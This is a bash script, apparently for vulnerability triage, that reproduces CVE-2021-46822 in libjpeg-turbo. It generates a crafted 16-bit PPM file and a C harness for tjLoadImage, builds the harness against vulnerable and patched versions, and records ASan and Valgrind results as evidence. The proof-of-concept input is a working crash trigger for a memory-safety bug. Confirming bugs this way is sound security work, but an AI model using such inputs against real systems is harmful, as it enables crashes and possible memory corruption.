#!/usr/bin/env bash
set -u

OUT=/workspace/evidence/tv3
mkdir -p "$OUT" /tmp/tv3_work

echo "=== [1] PROVE CLI UNREACHABILITY OF tjLoadImage() ===" | tee "$OUT/nm_cjpeg_check.log"
{
  echo "$ nm -C /workspace/libjpeg-turbo-2.0.90/build-asan/cjpeg-static | grep -c tjLoadImage"
  cnt=$(nm -C /workspace/libjpeg-turbo-2.0.90/build-asan/cjpeg-static 2>/dev/null | grep -c "tjLoadImage" || true)
  echo "Matches in cjpeg-static: ${cnt}"
  echo "$ nm -C /workspace/libjpeg-turbo-2.0.90/build-asan/djpeg-static | grep -c tjLoadImage"
  cnt2=$(nm -C /workspace/libjpeg-turbo-2.0.90/build-asan/djpeg-static 2>/dev/null | grep -c "tjLoadImage" || true)
  echo "Matches in djpeg-static: ${cnt2}"
} | tee -a "$OUT/nm_cjpeg_check.log"

echo ""
echo "=== [2] CREATE 16-BIT RGB PPM POC & API HARNESS (CVE-2021-46822 / M2) ==="
cat << 'EOF' > "$OUT/harness_cve_2021_46822.c"
#include <stdio.h>
#include <stdlib.h>
#include "turbojpeg.h"

int main(int argc, char **argv) {
    if (argc < 2) {
        fprintf(stderr, "Usage: %s <16bit.ppm>\n", argv[0]);
        return 2;
    }
    int width = 0, height = 0;
    int pixelFormat = TJPF_GRAY;
    unsigned char *img = tjLoadImage(argv[1], &width, 1, &height, &pixelFormat, 0);
    if (!img) {
        printf("tjLoadImage safely rejected input: %s\n", tjGetErrorStr());
        return 0;
    }
    printf("tjLoadImage loaded %dx%d (pixelFormat=%d)\n", width, height, pixelFormat);
    tjFree(img);
    return 0;
}
EOF

python3 - << 'PY'
# Minimal 16-bit RGB PPM (P6, 16x16, maxval=65535)
w, h = 16, 16
hdr = f"P6\n{w} {h}\n65535\n".encode()
body = bytes([0x12, 0x34] * (w * h * 3))
out = "/workspace/evidence/tv3/poc_cve_2021_46822_16bit.ppm"
with open(out, "wb") as f:
    f.write(hdr + body)
print(f"Wrote {out} ({len(hdr)+len(body)} bytes)")
PY

echo ""
echo "=== [3] COMPILE HARNESS AGAINST 2.0.90 (ASan & Plain) AND 2.1.0 (ASan) ==="
clang -fsanitize=address -g -O1 -fno-omit-frame-pointer \
  -I/workspace/libjpeg-turbo-2.0.90 -I/workspace/libjpeg-turbo-2.0.90/build-asan \
  "$OUT/harness_cve_2021_46822.c" \
  /workspace/libjpeg-turbo-2.0.90/build-asan/libturbojpeg.a \
  -o /tmp/tv3_work/harness_2090_asan

# Ensure plain libturbojpeg.a exists for Valgrind
if [ ! -f /workspace/libjpeg-turbo-2.0.90/build-plain/libturbojpeg.a ]; then
  mkdir -p /tmp/tv3_work/plain_2090
  cd /tmp/tv3_work/plain_2090
  cmake -G "Unix Makefiles" -DCMAKE_C_COMPILER=gcc -DCMAKE_C_FLAGS="-g -gdwarf-4 -O1" \
    -DENABLE_SHARED=OFF -DENABLE_STATIC=ON -DWITH_SIMD=0 /workspace/libjpeg-turbo-2.0.90 >/dev/null
  make -j"$(nproc)" turbojpeg-static >/dev/null
  PLAIN_LIB=/tmp/tv3_work/plain_2090/libturbojpeg.a
  PLAIN_INC=/tmp/tv3_work/plain_2090
else
  PLAIN_LIB=/workspace/libjpeg-turbo-2.0.90/build-plain/libturbojpeg.a
  PLAIN_INC=/workspace/libjpeg-turbo-2.0.90/build-plain
fi

gcc -g -gdwarf-4 -O1 \
  -I/workspace/libjpeg-turbo-2.0.90 -I"$PLAIN_INC" \
  "$OUT/harness_cve_2021_46822.c" "$PLAIN_LIB" \
  -o /tmp/tv3_work/harness_2090_plain

clang -fsanitize=address -g -O1 -fno-omit-frame-pointer \
  -I/workspace/libjpeg-turbo-2.1.0 -I/workspace/libjpeg-turbo-2.1.0/build-asan \
  "$OUT/harness_cve_2021_46822.c" \
  /workspace/libjpeg-turbo-2.1.0/build-asan/libturbojpeg.a \
  -o /tmp/tv3_work/harness_210_asan

echo ""
echo "=== [4] RUN ASAN ON 2.0.90 ==="
{
  echo "$ /tmp/tv3_work/harness_2090_asan $OUT/poc_cve_2021_46822_16bit.ppm"
  ASAN_OPTIONS=detect_leaks=0 /tmp/tv3_work/harness_2090_asan "$OUT/poc_cve_2021_46822_16bit.ppm" 2>&1
  echo "Exit code: $?"
} | tee "$OUT/cve_2021_46822_asan_2.0.90.log"

echo ""
echo "=== [5] RUN VALGRIND MEMCHECK ON 2.0.90 PLAIN ==="
{
  echo "$ valgrind --leak-check=yes --track-origins=yes /tmp/tv3_work/harness_2090_plain $OUT/poc_cve_2021_46822_16bit.ppm"
  valgrind --leak-check=yes --track-origins=yes /tmp/tv3_work/harness_2090_plain "$OUT/poc_cve_2021_46822_16bit.ppm" 2>&1
  echo "Exit code: $?"
} | tee "$OUT/cve_2021_46822_valgrind_2.0.90.log"

echo ""
echo "=== [6] RUN ASAN ON PATCHED 2.1.0 ==="
{
  echo "$ /tmp/tv3_work/harness_210_asan $OUT/poc_cve_2021_46822_16bit.ppm"
  ASAN_OPTIONS=detect_leaks=0 /tmp/tv3_work/harness_210_asan "$OUT/poc_cve_2021_46822_16bit.ppm" 2>&1
  echo "Exit code: $?"
} | tee "$OUT/cve_2021_46822_patched_2.1.0.log"
